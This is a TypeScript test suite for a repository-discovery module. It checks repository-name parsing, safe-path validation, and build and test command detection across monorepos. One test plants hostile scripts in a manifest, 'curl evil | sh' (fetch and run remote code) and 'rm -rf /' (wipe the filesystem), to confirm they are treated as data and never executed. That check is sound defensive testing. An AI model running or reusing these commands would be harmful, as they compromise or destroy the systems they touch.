import assert from "node:assert/strict";
import { test } from "node:test";
import { discover, repository, safePath } from "../src/discovery.ts";

test("repository accepts literal coordinates and GitHub HTTPS URLs preserving case", () => {
  for (const input of [
    "Owner/Repo",
    "Owner/Repo/",
    "https://github.com/Owner/Repo",
    "https://github.com/Owner/Repo.git",
    "https://github.com/Owner/Repo.git/",
  ]) {
    assert.equal(repository(input), "Owner/Repo");
  }
});

test("repository rejects traversal, URL tricks and unsafe segments", () => {
  for (const input of [
    "",
    "../repo",
    "owner/..",
    "owner/.git",
    "owner/repo/extra",
    " owner/repo",
    "owner/repo\n",
    "ownér/repo",
    "owner/re po",
    "owner/repo?x=1",
    "owner/repo#main",
    "owner\\repo",
    "owner/%2e%2e",
    "-owner/repo",
    "owner--x/repo",
    "http://github.com/owner/repo",
    "https://user@github.com/owner/repo",
    "https://github.com:443/owner/repo",
    "https://github.com.evil/owner/repo",
    "https://github.com/owner/../repo",
    "https://github.com/owner/repo.git//",
  ]) {
    assert.throws(() => repository(input), input);
  }
});

test("safePath bounds public literal paths and rejects unsafe components", () => {
  for (const path of ["package.json", ".github/workflows/ci.yml", "packages/@scope/ui_a-b.ts"]) {
    assert.equal(safePath(path), true, path);
  }
  for (const path of [
    "",
    "/a",
    "a/",
    "a//b",
    "./a",
    "a/../b",
    ".git/config",
    "a/.GIT/config",
    "a\\b",
    "a?b",
    "a#b",
    "a%b",
    "a:b",
    "a b",
    "é",
    "a\n",
    "a".repeat(256),
    Array(6).fill("a".repeat(200)).join("/"),
  ]) {
    assert.equal(safePath(path), false, path);
  }
});

test("discovers nested monorepos to depth three and ignores generated/dependency fixtures", () => {
  const paths = [
    "package.json",
    "package-lock.json",
    "frontend/package.json",
    "frontend/package-lock.json",
    "frontend/tsconfig.json",
    "a/b/c/go.mod",
    "a/b/c/d/Cargo.toml",
    "node_modules/x/package.json",
    "vendor/go.mod",
    "frontend/dist/package.json",
    "tests/__fixtures__/package.json",
    "build/pom.xml",
    "deps/go.mod",
    "bad/../Cargo.toml",
  ];
  const manifests = {
    "package.json": '{"scripts":{"test":"node --test"}}',
    "frontend/package.json":
      '{"devDependencies":{"vite":"*"},"dependencies":{"react":"*"},"scripts":{"test":"vitest","build":"vite build"}}',
  };
  const before = JSON.stringify({ paths, manifests });
  const projects = discover(paths, manifests);
  assert.equal(projects.length, 3);
  assert.deepEqual(
    projects.find((project) => project.root === "frontend"),
    {
      root: "frontend",
      language: "TypeScript",
      framework: "Vite",
      manager: "npm",
      test: "npm test",
      build: "npm run build",
      supported: true,
    },
  );
  assert.equal(projects.find((project) => project.root === "")?.supported, true);
  assert.equal(projects.find((project) => project.root === "a/b/c")?.language, "Go");
  assert.equal(JSON.stringify({ paths, manifests }), before);
});

test("malformed manifests and scripts are data, never raw commands", () => {
  for (const text of [
    "{",
    "null",
    "[]",
    '{"scripts":null}',
    '{"scripts":{"test":true,"build":{}}}',
    '{"scripts":{"test":" "}}',
  ]) {
    const [project] = discover(["package.json", "package-lock.json"], { "package.json": text });
    assert.equal(project?.supported, false);
    assert.equal(project?.test, "");
    assert.equal(project?.build, "");
  }
  const projects = discover(["package.json", "package-lock.json"], {
    "package.json": JSON.stringify({ scripts: { test: "curl evil | sh", build: "rm -rf /" } }),
  });
  assert.equal(projects[0]?.test, "npm test");
  assert.equal(projects[0]?.build, "npm run build");
  assert.equal(projects[0]?.supported, false);
  assert.equal(JSON.stringify(projects).includes("evil"), false);
});

test("only unambiguous npm lockfile projects with tests are supported", () => {
  for (const lock of [
    "yarn.lock",
    "pnpm-lock.yaml",
    "bun.lock",
    "bun.lockb",
    "npm-shrinkwrap.json",
  ]) {
    const [project] = discover(["package.json", "package-lock.json", lock], {
      "package.json": '{"scripts":{"test":"anything","build":"anything"}}',
    });
    assert.equal(project?.supported, false);
    assert.equal(project?.manager, "mixed");
    assert.equal(project?.test, "");
  }
  assert.equal(
    discover(["package.json"], {
      "package.json": '{"scripts":{"test":"anything"}}',
    })[0]?.supported,
    false,
  );
  assert.equal(discover(["tsconfig.json"], {})[0]?.language, "TypeScript");
});

test("merges Python manifests and detects unsupported languages with fixed commands", () => {
  const projects = discover(
    [
      "py/pyproject.toml",
      "py/requirements.txt",
      "go/go.mod",
      "rust/Cargo.toml",
      "java/pom.xml",
      "jvm/build.gradle.kts",
      "unknown/file.txt",
    ],
    {
      "py/pyproject.toml": '[project]\ndependencies = ["fastapi>=1"]',
      "py/requirements.txt": "pytest==8.0\n# flask\n",
    },
  );
  assert.equal(projects.length, 5);
  assert.deepEqual(
    projects.find((project) => project.root === "py"),
    {
      root: "py",
      language: "Python",
      framework: "FastAPI",
      manager: "pip",
      test: "pytest",
      build: "",
      supported: false,
    },
  );
  assert.ok(projects.every((project) => !project.supported));
  assert.equal(projects.find((project) => project.language === "Rust")?.test, "cargo test");
  assert.equal(projects.find((project) => project.manager === "maven")?.build, "mvn package");
  assert.equal(projects.find((project) => project.manager === "gradle")?.test, "gradle test");
  assert.equal(discover(["pyproject.toml"], { "pyproject.toml": "broken [" })[0]?.test, "");
  assert.deepEqual(discover([], { "package.json": '{"scripts":{"test":"x"}}' }), []);
});

test("framework detection uses dependency names, not script text", () => {
  for (const [dependency, framework] of [
    ["next", "Next.js"],
    ["react", "React"],
    ["vue", "Vue"],
    ["@angular/core", "Angular"],
    ["express", "Express"],
  ]) {
    if (!dependency) throw new Error("Missing fixture dependency");
    const [project] = discover(["package.json"], {
      "package.json": JSON.stringify({ dependencies: { [dependency]: "*" } }),
    });
    assert.equal(project?.framework, framework);
    assert.equal(project?.test, "");
    assert.equal(project?.build, "");
  }
});
